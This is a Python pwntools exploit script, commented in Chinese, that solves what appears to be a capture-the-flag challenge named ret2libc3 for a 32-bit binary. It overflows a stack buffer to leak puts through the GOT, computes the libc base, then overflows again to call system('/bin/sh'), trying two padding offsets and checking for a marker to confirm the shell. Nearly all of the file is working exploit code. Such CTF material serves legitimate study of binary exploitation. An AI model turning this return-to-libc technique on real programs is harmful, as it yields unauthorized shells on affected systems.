#!/usr/bin/env python3
"""ret2libc3 —— system 和 "/bin/sh" 都不在程序里，必须先泄漏 libc。

两个阶段：
  阶段 1  [puts@plt][main][puts@got]  → 打印 puts 的真实地址，算 libc base
  阶段 2  回到 main 再溢出一次        → [system][占位]["/bin/sh"]

一个必须讲清楚的细节：这个二进制里 main 的第一条语句之后有

    804861b: and esp, 0xfffffff0
    804861e: add esp, 0xffffff80

也就是 GCC 的 16 字节栈对齐。buf 是用 `lea eax,[esp+0x1c]` 算出来的，所以
main 入口处 esp % 16 的取值会改变 buf 到 ebp 的距离：

    第一次（被 __libc_start_main 正常 call 进来）  buf = ebp-0x6c → 填充 0x70
    第二次（被我们用 ret 拐进来，对齐变了 8 字节） buf = ebp-0x64 → 填充 0x68

因此第二阶段按 0x68 / 0x70 依次尝试，第一次拿到正常 shell 就停。
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from pwn import ELF, flat, log, sleep, u32

from common import load, launch_with_libc, prove

BIN = "challenges/ret2libc3/ret2libc3"
LIBC = "challenges/ret2libc3/libc.so"
LD = "env/glibc-2.23-i386/ld-2.23.so"
FIRST_OFFSET = 0x6C + 4          # 第一次进入 main 时的 buf→ebp 距离
SECOND_OFFSETS = (0x64 + 4, 0x6C + 4)

MARK = b"__EX2A_SHELL_OK__"


def stage1(sh, elf) -> int:
    """泄漏 puts 的真实地址并返回 libc base。"""
    sh.recvuntil(b"Can you find it !?")
    sh.sendline(flat(b"A" * FIRST_OFFSET, elf.plt["puts"], elf.symbols["main"], elf.got["puts"]))
    leak = u32(sh.recv(4))
    sh.recvline()
    return leak


def attempt(second_offset: int):
    """按给定偏移跑完两个阶段；成功则返回仍可交互的 shell。"""
    elf = load(BIN)
    libc = ELF(str(Path(elf.path).parent / "libc.so"), checksec=False)

    sh = launch_with_libc(BIN, LIBC, LD)
    leak = stage1(sh, elf)
    libc_base = leak - libc.symbols["puts"]
    if libc_base & 0xFFF:
        raise SystemExit(f"[!] libc base {libc_base:#x} 未按页对齐，libc 版本不匹配")
    log.success("leak: puts = %#x → libc base = %#x", leak, libc_base)

    system = libc_base + libc.symbols["system"]
    binsh = libc_base + next(libc.search(b"/bin/sh\x00"))
    log.info("第二阶段：填充 %#x 字节，栈帧 [system=%#x][0xdeadbeef][/bin/sh=%#x]",
             second_offset, system, binsh)

    sh.recvuntil(b"Can you find it !?")
    sh.sendline(flat(b"A" * second_offset, system, 0xDEADBEEF, binsh))
    sleep(0.5)
    sh.sendline(b"echo " + MARK)
    if MARK not in sh.recvrepeat(1.5):
        sh.close()
        return None
    return sh


def main() -> int:
    for off in SECOND_OFFSETS:
        sh = attempt(off)
        if sh is not None:
            log.success("第二阶段偏移 %#x 命中，拿到 shell", off)
            return 0 if prove(sh) else 1
        log.warning("第二阶段偏移 %#x 未命中（栈对齐不同），换下一个", off)
    log.failure("所有候选偏移都没拿到 shell")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
